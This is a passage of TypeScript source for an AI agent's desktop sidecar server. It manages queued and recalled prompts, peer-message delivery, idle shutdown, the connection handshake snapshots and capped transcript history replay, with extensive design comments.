   * which is only true before the first attach.
   */
  private lastPublishedPresence: ActivityPresence | null = null
  /**
   * Queued prompts already requeued once after a turn refused them. Bounds the
   * boundary-drain retry to one attempt per prompt; entries are removed as soon
   * as a turn durably accepts the prompt, so this only ever holds failures.
   */
  private readonly retriedQueuedPromptKeys = new Set<string>()
  /**
   * Explicit send-now requests that can release a settled workspace review.
   */
  private readonly forcedReconciliationPromptIds = new Set<string>()
  /**
   * D1a — messages sent mid-turn that are waiting for the running response and
   * have NOT been announced to the transcript yet, keyed by the uuid they will
   * carry when they are. Holding the prompt here (rather than reading it back
   * off the queue) is what lets the commit happen from the engine's consumption
   * signal, which reports a uuid and nothing else.
   *
   * Exactly one path removes an entry, and each removal announces the message:
   * the engine consuming it mid-turn (the lifecycle listener below), or
   * `drainQueuedPrompts` starting a turn of its own for it. A staged row is
   * additionally intersected with the LIVE queue when the snapshot is built, so
   * a row cannot outlive the message even if a future path drops a command
   * without telling this map.
   */
  private readonly stagedPrompts = new Map<
    string,
    { prompt: AppSubmitPrompt; serializedBytes: number; isMeta?: boolean; submitId?: string }
  >()
  private largeReceiveWindowStart = 0
  private largeReceiveBytes = 0
  private questionReceiveWindowStart = 0
  private questionReceiveBytes = 0
  private browserReceiveWindowStart = 0
  private browserReceiveBytes = 0
  private bufferedReceiveWindowStart = 0
  private bufferedReceiveBytes = 0
  /** Last staged list actually published, for `broadcastQueuedPrompts`. */
  private lastQueuedPromptsKey: string = EMPTY_QUEUED_PROMPTS_KEY
  /**
   * D1b — staged messages a recall took off the queue, kept only so a LATE
   * delivery signal can still write their transcript row.
   *
   * The window is real: the engine snapshots the queue, awaits, and only then
   * fires `notifyCommandLifecycle` + `removeFromQueue` (`src/query.ts:1768` →
   * `:1842`). A recall inside it removes a command the model has already been
   * given. If recall simply forgot the message, the delivery signal that arrives
   * a moment later would find nothing staged and the transcript would never show
   * a message the model received — the exact inverse of the bug D1a fixed, and
   * just as silent.
   *
   * Carries the recall's `requestId` so the correction can be addressed to the
   * answer the user already saw: this branch is the ONLY place the race is
   * observable, so it is where the "it went anyway" result comes from.
   *
   * Bounded by `MAX_QUEUED_PROMPTS` with oldest-out eviction, and cleared when
   * the running turn ends: no delivery signal for these uuids can arrive after
   * that, so an entry that survives it is dead weight holding a full prompt.
   */
  private readonly recalledPrompts = new Map<
    string,
    { prompt: AppSubmitPrompt; serializedBytes: number; isMeta?: boolean; requestId: string }
  >()
  /**
   * D1b — how many of ONE recall's messages turned out to have been delivered,
   * accumulated per recall requestId until the microtask below reports them.
   *
   * The engine signals consumption one uuid at a time, in a synchronous loop
   * (`src/query.ts:1836-1842`), so a recall of three messages that all went
   * anyway produced three corrections, each of them claiming exactly one message.
   * The user read three contradictory statements about one action, and none of
   * them was the true count. Coalescing on the microtask boundary is what makes
   * the correction one true statement: the whole loop has run by then.
   */
  private readonly lateRecallDeliveries = new Map<string, number>()
  private lateRecallFlushScheduled = false
  /**
   * A peer message sitting on the engine queue that still owes a transcript row.
   *
   * Deliberately NOT `stagedPrompts`: that map is the user's waiting-messages
   * strip (`queuedPromptItems` reads it) and the vocabulary a recall takes
   * messages back from. A peer message is not the user's draft, so it must
   * neither appear there nor be recallable into the composer. It needs only the
   * one thing staging also buys, a row written when the engine actually takes
   * the message, so it gets its own map and nothing else.
   *
   * Emptied by whichever path delivers the message, never both: the lifecycle
   * signal below when a BUSY session's running turn drains it at a tool
   * boundary, or `drainOneTaskNotification` when an idle session starts a turn
   * for it and `startTurn` announces it there. `dequeue` fires no lifecycle
   * signal, so the idle path cannot reach the announcement below.
   */
  private readonly pendingPeerAnnouncements = new Map<
    string,
    { prompt: string; origin: MessageOrigin }
  >()
  /**
   * Peer messages this process put on the engine queue and has not yet acked:
   * engine queue uuid → main's `messageId`.
   *
   * Main holds its copy until the ack and the ack now goes at CONSUMPTION, so
   * every entry is a message main is still responsible for. It dies with the
   * process deliberately — that is exactly the set main must redeliver, and main
   * already holds it. Bounded by `MAX_PENDING_PEER_MESSAGES`, which is what
   * makes the reverse lookup below a scan rather than a third map.
   */
  private readonly unconsumedPeerMessages = new Map<string, string>()
  /**
   * Peer message ids this session has already consumed — the effectively-once
   * half of at-least-once delivery.
   *
   * The duplicate this suppresses is the one a late ack buys: the model read the
   * message, the process died before main heard the ack, and main redelivers
   * after the next ready. So the recognition has to outlive the process, and the
   * store that already does is the transcript — a consumed peer message persists
   * as a peer-origin row keyed by the message id (`seedConsumedPeerMessages`).
   * The dedupe state therefore lasts exactly as long as the row a duplicate
   * would double: lose the row and the duplicate is no longer a duplicate.
   */
  private readonly consumedPeerMessages = new Set<string>()
  /**
   * IDLE-PARK (decisions/IDLE-PARK.md §3, R2-F2) — the parking latch. Set
   * synchronously in `handlePark` once the gate passes; a submit arriving AFTER
   * the latch is rejected `session_disconnected` before `activeTurn` is touched,
   * so the turn never starts (no turn loss). One-way per process: a latched
   * sidecar is exiting.
   */
  private parking = false
  /** Serializes conversation rewinds/forks and fail-closes submit during mutation. */
  private conversationMutationInFlight = false
  /**
   * IDLE-PARK — count of accepted verbs whose DURABLE write is still in flight
   * (account ops, session actions). The turn/permission/task gates below see
   * none of these: they are dispatched fire-and-forget, and several of them
   * (vault token refresh, fork transcript write) leave a lockfile or a
   * half-written file behind if the process exits mid-flight. Incremented
   * synchronously at dispatch, decremented when the promise settles.
   */
  private inFlightDurableWrites = 0
  private questionWritesInFlight = 0
  /** One-shot guard for the wham/usage populate (accounts snapshot). */
  private usageRefreshStarted = false
  /** Armed while zero connections are open; cleared on connect/close (CC-3). */
  private idleTimer: ReturnType<typeof setTimeout> | null = null

  constructor(options: SidecarServerOptions) {
    this.sessionId = options.sessionId
    this.engineSessionId = options.engineSessionId
    this.generation = options.generation ?? randomUUID()
    this.controller = options.controller
    this.loadRecoveredPrompts = options.loadRecoveredPrompts
    this.recoveredUnavailableCount = Math.max(0, Math.min(Number.MAX_SAFE_INTEGER, options.recoveredUnavailableCount ?? 0))
    this.permissions = options.permissions ?? null
    this.settings = options.settings ?? null
    this.agentConfig = options.agentConfig ?? null
    this.goals = options.goals ?? null
    this.tasks = options.tasks ?? null
    this.lidWork = options.lidWork ?? null
    this.workers = options.workers ?? null
    this.leases = options.leases ?? null
    this.taskControl = options.taskControl ?? null
    this.panelTaskReaper = options.panelTaskReaper ?? null
    this.runControls = options.runControls ?? null
    this.sessionActions = options.sessionActions ?? null
    this.contextBreakdown = options.contextBreakdown ?? null
    this.accounts = options.accounts ?? null
    this.workspaceTrust = options.workspaceTrust ?? null
    this.onWorkspaceTrusted = options.onWorkspaceTrusted ?? null
    this.diagnostics = options.diagnostics ?? null
    this.workspaceObserver = options.workspaceObserver
    this.remoteSettings = options.remoteSettings ?? null
    this.slashCatalog = options.slashCatalog ?? []
    this.history = options.history ?? []
    this.setRecoveredPrompts(options.recoveredPrompts ?? [])
    this.seedConsumedPeerMessages()
    this.historySourceTruncated = options.historySourceTruncated ?? false
    this.unavailableParentToolUseIds = options.unavailableParentToolUseIds ?? []
    this.projectHistory = options.projectHistory ?? null
    this.loadEarlierHistory =
      options.loadEarlierHistory ?? readEarlierDisplayHistory
    this.turnInterrupted = options.turnInterrupted ?? false
    this.idleTtlMs = options.idleTtlMs ?? 0
    this.onIdle = options.onIdle ?? null
    this.onPark = options.onPark ?? null
    this.titleGenerator = createSessionTitleGenerator({
      engineSessionId: this.engineSessionId,
      resumed: options.resumed ?? false,
      ...(options.titleDeps ? { deps: options.titleDeps } : {}),
    })
    this.readGeneratedImage =
      options.readGeneratedImage ?? readGeneratedImageForPreview
    this.sessionActionResultMaxBytes =
      options.sessionActionResultMaxBytes ?? MAX_OUTBOUND_FRAME_BYTES
    this.log = options.log ?? (line => process.stderr.write(`${line}\n`))
    this.wrapOutboundFrame = options.wrapOutboundFrame ?? null
    this.onDeliveryStage = options.onDeliveryStage ?? null
    this.onFrameDropped = options.onFrameDropped ?? null
    this.onTurnLifecycle = options.onTurnLifecycle ?? null
    this.onConnectionReady = options.onConnectionReady
    this.turnStallMs = options.turnStallMs ?? DEFAULT_TURN_STALL_MS

    // Subscribe once; broadcast every event to all connected clients as a raw
    // `event` frame. (P1-0 has one client, but the fan-out matches the WS
    // server's broadcast model.)
    this.unsubscribeDiagnostics = this.diagnostics?.subscribe(() => {
      for (const connection of this.connections) this.sendDiagnosticsSnapshot(connection)
    }) ?? null
    this.unsubscribeHandoffStatus = this.controller.subscribeHandoffStatus(() => {
      this.publishHandoffState()
      this.scheduleDiagnostics()
    })
    this.unsubscribe = this.controller.subscribe(event => {
      // One verdict per event: `observe` also tracks the turn's pending tool
      // uses. A background worker's out-of-turn steps are not the conversation
      // continuing; a foreground worker's steps are part of its turn.
      const turnOwned = event.type !== 'message' || this.turnFrames.observe(event.message)
      if (event.type === 'message' && (event.message.type === 'user' || event.message.type === 'result') && turnOwned) {
        void this.workspaceObserver?.conversationContinued().then(() => {
          for (const connection of this.connections) this.sendActivity(connection, this.currentPresence())
        }).catch(error => this.log(`[sidecar] workspace branch observation failed: ${String(error)}`))
      }
      this.runControls?.observeSessionEvent?.(event)
      // Before the broadcast: `broadcastEvent` returns early with no clients
      // attached, and a turn that hangs with the window closed is exactly the
      // case this needs to see.
      if (
        event.type === 'turn.status' ||
        (event.type === 'message' &&
          event.message.type === 'system' &&
          event.message.subtype === 'compact_boundary' &&
          event.message.parent_tool_use_id == null)
      ) {
        this.invalidateContextBreakdown()
      }
      if (event.type === 'message' && event.message.type === 'result' && event.message.subtype === 'handoff') {
        const handoff = event.message as SDKResultHandoff
        this.handoffResult = { operationId: handoff.operation_id,
          tipUuid: handoff.transcript_boundary.tip_uuid, toolUseId: handoff.transcript_boundary.tool_use_id }
      }
      if (event.type === 'turn.status') {
        if (event.activeTurn) {
          this.handoffResult = null
          this.handoffReadySent = false
          this.handoffCancellationSent = false
        } else queueMicrotask(() => {
          this.publishHandoffReady()
          this.scheduleDiagnostics()
          // Late tool receipts can reopen admission after the turn finalizer's
          // drain already observed the unresolved-effects fence.
          this.scheduleBoundaryDrain()
        })
      }
      this.observeTurnEvent(event, turnOwned)
      this.broadcastEvent(event)
      this.observeGeneratedImageEvent(event)
      // Controller turn boundaries and permission open/close can move presence.
      // Sidecar-owned turn finalizers also publish after clearing their flag.
      // NOT every event: `message` fires many times a second during streaming
      // and cannot change either input, so recomputing on it would be pure cost.
      if (
        event.type === 'turn.status' ||
        event.type === 'permission.requested' ||
        event.type === 'permission.resolved'
      ) {
        this.publishActivity()
      }
      // NO per-turn context-breakdown refresh. The analysis is not cheap enough
      // to be automatic: `analyzeContextUsage` fans out to ~10
      // `countTokensWithFallback` calls (system prompt, tool schemas, each memory
      // file, each agent, skills, messages), each a real
      // `anthropic.beta.messages.countTokens`, and on failure a HAIKU SAMPLING
      // fallback (`src/services/tokenEstimation.ts:82-112,177`). Worse on a
      // `gpt-*` session: `getAnthropicClient` re-derives the provider from the
      // MODEL STRING, so count_tokens takes the Codex path, fails, and bills the
      // Anthropic fallback instead. Per turn, per session, that is a real cost for
      // a panel nobody may open. `/context` pays it only on explicit user demand.
      // The breakdown is recomputed only by the on-demand request verb; a
      // turn-boundary refresh belongs there, not here.
    })
    // The terminal REPL owns an equivalent between-turn drain. Desktop submits
    // straight to this sidecar, so this process owns the idle wake-up for its
    // single engine session. Never submit from this synchronous listener.
    this.unsubscribeTaskNotificationQueue = subscribeToCommandQueue(() => {
      // D1a — the queue is the source of truth for what is still waiting, so
      // every change to it republishes the staged list. Synchronous, unlike the
      // drain below: this is a read, not a turn.
      this.broadcastQueuedPrompts()
      this.scheduleBoundaryDrain()
    })
    // D1a — the engine's own consumption signal. `notifyCommandLifecycle(uuid,
    // 'started')` fires on the drain that actually takes a queued command into
    // the running turn (`src/query.ts:1839`), immediately before
    // `removeFromQueue`, which makes it the exact moment a staged message
    // becomes real. The sidecar's older comment claimed no such signal existed
    // without reaching into engine internals; it was already wrong when written.
    //
    // FRAGILE BY CONSTRUCTION: `setCommandLifecycleListener` holds ONE slot
    // (`src/utils/commandLifecycle.ts:8`), not a subscriber set, so a second
    // claimant in this process silently takes the signal away from whoever
    // claimed it first. Nothing else claims it here: the only other setter is
    // `src/cli/remoteIO.ts:159`, reached solely by constructing `RemoteIO`,
    // which only `src/cli/print.ts` does and no sidecar path imports. The
    // N-process model (one engine session per process) is what keeps this to one
    // SidecarServer per process; `close()` releases the slot.
    //
    // The engine HAS its own emitter for this and it is deliberately unused.
    // `QueryEngine` already yields a `type:'user'` SDK message for a consumed
    // `queued_command`, keyed on `source_uuid` (`src/QueryEngine.ts:1009-1031`),
    // and it is inert here only because nothing in the sidecar sets
    // `replayUserMessages` (default false, `src/QueryEngine.ts:258`). Turning it
    // on is not free: the same flag also builds `messagesToAck`
    // (`src/QueryEngine.ts:553`), which re-yields the turn's own initial user
    // messages as replays (`:866-883`). The sidecar already broadcasts that row
    // itself, so every ordinary turn would gain a duplicate user row in the raw
    // event stream and in the transcript built from it. Paying that on every
    // turn to avoid the slot below was the worse trade.
    //
    // The single-server-per-process invariant is load-bearing (a second
    // claimant leaves the first's staged messages with no path to the
    // transcript), so a takeover from a LIVE owner is logged loudly rather than
    // left to be inferred from messages that never appear.
    if (commandLifecycleOwner !== null && !commandLifecycleOwner.closed) {
      this.log(
        '[sidecar] command-lifecycle listener taken over by a second SidecarServer in this process; the previous session will not commit its staged messages',
      )
    }
    setCommandLifecycleListener((uuid, state, timestamp, agentOutcome) => {
      if (state !== 'started') return
      if (agentOutcome) this.broadcastPromptMessage(agentOutcome.prompt, uuid, undefined, agentOutcome.origin, timestamp)
      this.announcePeerDelivery(uuid)
      this.commitStagedPrompt(uuid, timestamp)
    })
    commandLifecycleOwner = this

    // C3 (PERMISSION-BOUNDARY.md §4) — emit a fresh snapshot on EVERY live
    // context change. Store-subscription (not emit-after-boundary-writes) is
    // required: the context also mutates without boundary involvement (C1
    // updates applied by the engine's decision path, PermissionRequest hooks
    // applying rules mid-turn).
    if (this.permissions) {
      let lastPermissionMode = this.permissions.getToolPermissionContext().mode
      this.unsubscribePermissionContext =
        this.permissions.subscribeToolPermissionContext(context => {
          if (context.mode !== lastPermissionMode) {
            this.invalidateContextBreakdown()
            lastPermissionMode = context.mode
          }
          this.broadcastPermissionContext(context)
        })
    }
    if (this.agentConfig) {
      this.unsubscribeAgentConfigSnapshot = this.agentConfig.subscribe(() => {
        this.broadcastAgentConfigSnapshot()
      })
    }
    if (this.goals) {
      this.unsubscribeGoalSnapshot = this.goals.subscribe(() => {
        this.broadcastThreadGoalSnapshot()
      })
    }
    if (this.tasks) {
      this.unsubscribeTasksSnapshot = this.tasks.subscribe(() => {
        this.broadcastTasksSnapshot()
      })
    }
    if (this.workers) {
      this.unsubscribeWorkersSnapshot = this.workers.subscribe(() => {
        void this.broadcastWorkersSnapshot()
      })
    }
    // P4-32b — the lease seam fans its own subscription out over the app-state
    // store (a spawn registers a lease, a finish releases one) AND the lease
    // manager's emitter (a failover or an account switch moves a lease with no
    // task mutation at all). Still no polling; see `leaseDomain.ts` §4.
    if (this.leases) {
      this.unsubscribeLeaseSnapshot = this.leases.subscribe(() => {
        this.broadcastLeaseSnapshot()
      })
    }
    // A finished worker's roster row is removed by the engine EVICTING its task,
    // not by a display filter — and until this owner existed nothing came back at
    // the engine's `evictAfter` deadline in the desktop, so the row stayed above
    // the composer for the rest of the session (`panelTaskReaper.ts`).
    if (this.panelTaskReaper) {
      this.stopPanelTaskReaper = this.panelTaskReaper.start()
    }
    // P4-24c — re-broadcast the run-controls snapshot whenever the session's
    // model/effort/fast actually changes. The domain's subscribe is change-detected
    // (no per-token storm), so this fires on a `*.set` verb OR any engine path that
    // moves those fields — the faces reflect live with no respawn.
    if (this.runControls) {
      const initialSnapshot = this.runControls.getSnapshot()
      let lastModelCurrent = initialSnapshot.model.current
      let lastModelSelected = initialSnapshot.model.selected
      let lastContextWindow = initialSnapshot.model.contextWindow
      this.unsubscribeRunControlsSnapshot = this.runControls.subscribe(() => {
        const snap = this.runControls?.getSnapshot()
        if (snap) {
          const { current, selected, contextWindow } = snap.model
          if (
            current !== lastModelCurrent ||
            selected !== lastModelSelected ||
            contextWindow !== lastContextWindow
          ) {
            this.invalidateContextBreakdown()
            lastModelCurrent = current
            lastModelSelected = selected
            lastContextWindow = contextWindow
          }
        }
        this.broadcastRunControlsSnapshot()
      })
    }

    // CC-3: the server starts with zero connections. A sidecar that is spawned
    // but never attached (a dev-harness spawn, or a supervisor that dies before
    // connecting) must not linger forever — arm the idle timer now. A real
    // supervisor attach cancels it well within the (generous) TTL.
    this.armIdleTimer()
    this.scheduleBoundaryDrain()

    // Catalog owner (decision #4): the sidecar no longer enumerates or broadcasts
    // the sessions catalog. A single main-supervised worker owns it and delivers
    // it to the renderer as a `sessions-catalog` host event
    // (`docs/migration/decisions/CATALOG-OWNERSHIP.md`), so no attached sidecar
    // pays the per-session enumeration plateau (the RAM-3.1 win).
  }

  /* --------------------------------------------------------------------- *
   * CC-3 — idle self-exit timer (SESSION-LIFETIME §2 janitor; L2-additive).
   * --------------------------------------------------------------------- */

  /**
   * Arm the idle timer iff enabled AND currently idle. Fires `onIdle` after
   * `idleTtlMs` of continuous zero-connection time. Re-checks the connection
   * count at fire time (belt-and-suspenders against a race between a late
   * connect and the timer callback).
   */
  private armIdleTimer(): void {
    if (this.idleTtlMs <= 0 || !this.onIdle) return
    if (this.idleTimer) return // already counting down
    if (this.connections.size > 0) return // a live connection: never TTL
    this.idleTimer = setTimeout(() => {
      this.idleTimer = null
      if (this.connections.size === 0) {
        this.log(
          `[sidecar] idle for ${this.idleTtlMs}ms with no supervisor connection — self-exiting (CC-3)`,
        )
        this.onIdle?.()
      }
    }, this.idleTtlMs)
  }

  /** Cancel the idle timer (a connection is open, or the server is closing). */
  private clearIdleTimer(): void {
    if (this.idleTimer) {
      clearTimeout(this.idleTimer)
      this.idleTimer = null
    }
  }

  /** Register a new client connection (called by the transport on connect). */
  addConnection(socket: SidecarSocketLike): Connection {
    // A live connection means this sidecar is attached — never idle-exit while
    // one is open (CC-3).
    this.clearIdleTimer()
    const connection: Connection = {
      socket,
      decoder: new FrameDecoder(Math.max(MAX_SUBMIT_FRAME_BYTES, MAX_QUESTION_REPLY_FRAME_BYTES), bytes => this.admitFrameBytes(bytes)),
      rateWindowStart: Date.now(),
      rateCount: 0,
      closed: false,
      deliveryConnectionEpoch: ++this.deliveryConnectionEpoch,
      loadEarlierAnchorUuid: null,
      loadEarlierReplayed: false,
      loadEarlierComplete: false,
      loadEarlierReadBytes: MAX_HISTORY_LOAD_EARLIER_BYTES,
      loadEarlierTerminalMessage: null,
      loadEarlierViewId: null,
      loadEarlierUnavailableParentToolUseIds: new Set(this.unavailableParentToolUseIds),
      loadEarlierGeneration: 0,
      loadEarlierOmitted: false,
      loadEarlierReplayOmitted: false,
    }
    this.connections.add(connection)
    this.scheduleDiagnostics()
    // Keep the `app.ready` handshake at the IPC attachment boundary.
    const readyPayload = {
      type: 'app.ready' as const,
      protocolVersion: 1 as const,
      inputEnabled: !this.activeTurn,
      activeTurn: this.activeTurn,
      abort: this.controller.getAbortState(),
      goalSnapshot: this.controller.getGoalSnapshot(),
      pendingPermissionRequests: this.controller.getPendingPermissionRequests(),
    }
    const restingUntil = this.controller.getRestingUntil?.() ?? null
    const preparedPayload = this.prepareOutboundPayload(readyPayload, 'ready', 'payload')
    if (preparedPayload) {
      this.send(connection, {
        kind: 'ready',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        engineSessionId: this.engineSessionId,
        ...(this.turnInterrupted ? { turnInterrupted: true } : {}),
        ...(restingUntil !== null ? { restingUntil } : {}),
        ...(this.workspaceObserver ? { workspace: this.workspaceObserver.getSnapshot() } : {}),
        payload: preparedPayload,
      })
    }
    this.publishHandoffState(connection)
    this.sendQuestionSnapshot(connection)
    // C3 — snapshot on attach, immediately after `ready` (a separate app-owned
    // frame; the engine-owned AppReadyPayload is deliberately not widened).
    if (this.permissions) {
      this.sendPermissionContext(
        connection,
        this.permissions.getToolPermissionContext(),
      )
    }
    // P4-3 — the settings source/precedence snapshot, after C3 (read-only,
    // point-in-time on attach; source/editable/managed model only, no values).
    this.sendSettingsSnapshot(connection)
    // P4-7 — agent definition config snapshot, after settings and before replay.
    this.sendAgentConfigSnapshot(connection)
    // Read-only goals, before replay and with no new
    // inbound vocabulary or renderer-authored state.
    this.sendThreadGoalSnapshot(connection)
    // P4-9 — read-only background-task snapshot, alongside the other P4-10
    // snapshots and before replay; no new inbound vocabulary or renderer-
    // authored task state.
    this.sendTasksSnapshot(connection)
    // Live worker snapshot, alongside the P4-9 tasks snapshot. It is read-only
    // and has no ordering dependency on history replay.
    this.sendWorkersSnapshot(connection)
    // P4-32b — read-only Codex lease snapshot (which account each agent in this
    // session's swarm is leasing), right after the worker roster it joins to.
    // Outbound only: there is no lease verb and no new inbound vocabulary.
    this.sendLeaseSnapshot(connection)
    // P4-24c — composer run-controls snapshot (current model/effort/fast + the real
    // selectable options + availability). Read-at-call + re-broadcast on change; no
    // renderer-authored state (the value/selection rides the app-owned write verbs).
    this.sendRunControlsSnapshot(connection)
    this.sendInlineCommands(connection)
    // P4-5 — redacted Codex account pool snapshot (the canonical domain read-seam),
    // after the other snapshots and before replay. Read-only + secretGuard-clean by
    // construction; re-broadcast after any pool-mutating account verb.
    this.sendAccountsSnapshot(connection)
    // The pool loads observation-only in the sidecar (no engine startup path
    // runs `initAccountPool`), so the first snapshot's usage hints are 0/null.
    // Fire the same read-only wham/usage GET the engine runs at startup, ONCE,
    // then re-broadcast the now-populated snapshot. Best-effort — a failure
    // (offline / stale tokens) leaves the initial snapshot untouched.
    this.refreshAccountsUsageOnce()
    // The composer needs the branch and sandbox state even if the inspector
    // is never opened. Reconnects get the complete result when available.
    this.sendWorkspaceTrustSnapshot(connection)
    if (this.diagnostics) {
      this.sendDomainSnapshot(connection, { getSnapshot: this.diagnostics.getPendingFacts }, 'diagnostics.facts', diagnostics => ({
        kind: 'diagnostics.facts',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        diagnostics,
      }))
    }
    this.sendDiagnosticsSnapshot(connection)
    // P4-13 — RemoteSettings read-seam (bridge status + command-filter truth),
    // after accounts and before replay. Read-only; re-broadcast after a
    // mutating `remoteSettings.*` verb.
    this.sendRemoteSettingsSnapshot(connection)
    // Catalog owner (decision #4): the cross-workspace sessions catalog is no
    // longer sent on attach — a single main-supervised worker owns it and pushes
    // it to the renderer as a `sessions-catalog` host event.
    // The rich slash-command catalog (name + arg-hint + description), before
    // history + any live event so the composer picker renders prototype-parity
    // rows on a fresh session's very first keystroke. Single-socket ordering
    // guarantees the renderer projects it before the user could type `/`.
    this.sendSlashCatalogSnapshot(connection)
    // D1a — messages already waiting for a running response. A renderer that
    // reloaded mid-turn has to get these back or a message the user already sent
    // is invisible until the turn ends. Normally sent only when there is
    // something to report: an attaching reader's own list already starts empty,
    // and an empty frame on every handshake is noise (the
    // `slash-catalog.snapshot` precedent).
    //
    // The exception is the one case where an attaching reader's list does NOT
    // start empty: main keeps the last published list in a sticky replay slot, so
    // a reader that attaches after "published [A], connection dropped, A
    // delivered" is handed [A] out of the replay and would keep showing a message
    // as waiting that the turn has already taken. The change that emptied the list
    // could not be published (no connection was open, so `broadcastQueuedPrompts`
    // sent nothing and committed nothing), which is exactly why the last PUBLISHED
    // key is the condition here: non-empty means somebody may still be holding it,
    // so send the empty snapshot once and commit it.
    const stagedForAttach = this.queuedPromptItems()
    if (
      stagedForAttach.length > 0 ||
      this.recoveredPromptCount > 0 ||
      this.lastQueuedPromptsKey !== EMPTY_QUEUED_PROMPTS_KEY
    ) {
      this.sendQueuedPrompts(connection, stagedForAttach)
      this.lastQueuedPromptsKey = this.queuedPromptsSnapshotKey(stagedForAttach)
    }
    if (this.recoveredUnavailableCount > 0) {
      this.sendError(connection, undefined, 'internal_error',
        `${this.recoveredUnavailableCount} saved input records could not be opened. Review the saved session files before resending.`, false)
    }
    // HOST-REQUEST-PLANE §4 step 4a — presence, last in the attach burst and
    // before history replay.
    //
    // Its VALUE is derived at ready: `currentPresence()` reads the same two
    // sources the `app.ready` payload above was built from, and nothing between
    // here and there can start a turn or open a permission prompt, so a freshly
    // ready idle session reports `idle` at once and is never simply absent from
    // `peers.list`. It is sent UNCONDITIONALLY, unlike the conditional snapshots
    // above it, because "no presence" and "idle" are different answers and only
    // one of them is true.
    //
    // Last rather than first because C3 pins `permission.context` immediately
    // after `ready` and that adjacency is a renderer contract; presence is not,
    // and it is `sticky` in main's retention table for the same reason as the
    // snapshots it joins — nothing re-sends it on a renderer reload, so an
    // evicted one would blank the very window `peers.list` exists to answer for.
    const attachPresence = this.currentPresence()
    this.lastPublishedPresence = attachPresence
    this.sendActivity(connection, attachPresence)
    // F2 — restored-history replay, after ready + C3 and before any live event
    // (single-socket ordering guarantees the renderer sees history first).
    this.sendHistoryAvailability(connection, this.sendHistoryReplay(connection))
    this.send(connection, {
      kind: 'history.replay.complete',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
    })
    queueMicrotask(() => this.publishHandoffReady())
    return connection
  }

  private sendHistoryAvailability(connection: Connection, ids = this.unavailableParentToolUseIds, recovered = false): void {
    this.send(connection, {
      kind: 'history.availability', protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      unavailableParentToolUseIds: [...ids],
      ...(recovered ? { recovered: true as const } : {}),
      ...(recovered && connection.loadEarlierViewId !== null
        ? { recoveryViewId: connection.loadEarlierViewId } : {}),
    })
  }

  /**
   * Send the read-only `slash-catalog.snapshot` (name + description + arg hint) to
   * one attaching connection. Display metadata only, secretGuard-clean by
   * construction; still goes through the normal outbound `send` path (secretGuard
   * + size cap). Skipped when the catalog is empty (probe / degraded load).
   */
  private sendSlashCatalogSnapshot(connection: Connection): void {
    if (this.slashCatalog.length === 0) return
    this.send(connection, {
      kind: 'slash-catalog.snapshot',
      protocolVersion: PROTOCOL_VERSION,
      sessionId: this.sessionId,
      commands: [...this.slashCatalog],
    })
  }

  /**
   * F2 (decisions/RESTORE-HISTORY.md) — replay the restored transcript to one
   * attaching connection as standard `event` frames with `replay: true`. The
   * NEWEST contiguous tail is kept under BOTH caps (frames + serialized bytes,
   * the same accounting main's replay buffer uses, so a renderer reload
   * preserves the same history — the ≤-buffer alignment is test-enforced). Any
   * omission emits the truncation-boundary error frame BEFORE the tail (the
   * main replay-buffer idiom): a capped replay is visibly lossy, never a
   * silent gap. Every frame goes through the normal outbound path —
   * prepareOutboundPayload (clone + JSON-safe) and send (secretGuard + size
   * cap) — the replay adds no security bypass.
   */
  private sendHistoryReplay(connection: Connection): string[] {
    const unavailable = new Set(this.unavailableParentToolUseIds)
    if (this.history.length === 0 && !this.historySourceTruncated) {
      this.sendAutoModeReviewReplay(connection)
      return [...unavailable]
    }

    const retained: ServerFrame[] = []
    let retainedBytes = 0
    let oldestRetainedUuid: string | undefined
    let truncated = this.historySourceTruncated
    // Walk newest → oldest so the cap keeps the most recent history. Stop (not
    // skip) at the first frame that would overflow: a contiguous newest tail,
    // never a mid-history hole.
    for (let i = this.history.length - 1; i >= 0; i--) {
      const message = this.history[i]!
      const prepared = this.prepareHistoryPayload(connection, message, 'history replay')
      if (!prepared) {
        // Un-serializable restored message (should not happen for
        // JSONL-round-tripped content) — an omission, so the replay is lossy.
        truncated = true
        connection.loadEarlierReplayOmitted = true
        connection.loadEarlierOmitted = true
        if (typeof message.parent_tool_use_id === 'string') unavailable.add(message.parent_tool_use_id)
        continue
      }
      const frame: ServerFrame = {
        kind: 'event',
        protocolVersion: PROTOCOL_VERSION,
        sessionId: this.sessionId,
        replay: true,
        event: prepared,
      }
      const frameBytes = Buffer.byteLength(JSON.stringify(frame), 'utf8')
      if (
        retained.length + 1 > MAX_HISTORY_REPLAY_FRAMES ||
        retainedBytes + frameBytes > MAX_HISTORY_REPLAY_BYTES
      ) {
        truncated = true
        break
      }
      retained.push(frame)
      retainedBytes += frameBytes
      // Walking newest -> oldest, so the LAST message accepted is the oldest one
      // put on THIS socket. That, not the loaded array, is where
      // `history.loadEarlier` has to reach back from: the caps may have dropped
      // an older prefix that was loaded but never sent, and that prefix is
      // exactly what the deeper read exists to recover.
      if (isTopLevelDisplayMessage(message) && typeof message.uuid === 'string') {
        oldestRetainedUuid = message.uuid
      }
    }
    // Per connection, and reset on every attach: this reader has just been sent
    // the ORIGINAL tail, whatever an earlier reader already recovered past.
    connection.loadEarlierAnchorUuid = oldestRetainedUuid ?? null
    connection.loadEarlierReplayed = retained.some(frame =>
      frame.kind === 'event' && frame.event.type === 'message' &&
      isTopLevelDisplayMessage(frame.event.message))
    connection.loadEarlierComplete = false
    connection.loadEarlierUnavailableParentToolUseIds = unavailable
    retained.reverse()

    if (truncated) {
      this.log(
        `[sidecar] history replay truncated: retained ${retained.length}/${this.history.length} events (${retainedBytes} bytes)`,
      )
      this.sendError(
        connection,
        HISTORY_REPLAY_TRUNCATION_REQUEST_ID,
        'internal_error',
        `Only the ${retained.length} most recent messages are shown.`,
        false,
      )
    }
    for (const frame of retained) {
      this.send(connection, frame)
    }
    this.sendAutoModeReviewReplay(connection)
    return [...unavailable]
  }

  /** A separate display store, never merged into SDK history or engine resume state. */
  private sendAutoModeReviewReplay(connection: Connection, recoveredMessages?: SDKMessage[]): void {
    try {
      let bytes = 0
      let count = 0
      const toolUseIds = recoveredMessages && new Set(recoveredMessages.flatMap(message => {
        if (message.type !== 'assistant' || !Array.isArray(message.message.content)) return []
        return message.message.content.flatMap(block =>
          block && typeof block === 'object' && 'type' in block && block.type === 'tool_use' &&
          'id' in block && typeof block.id === 'string' ? [block.id] : [])
      }))
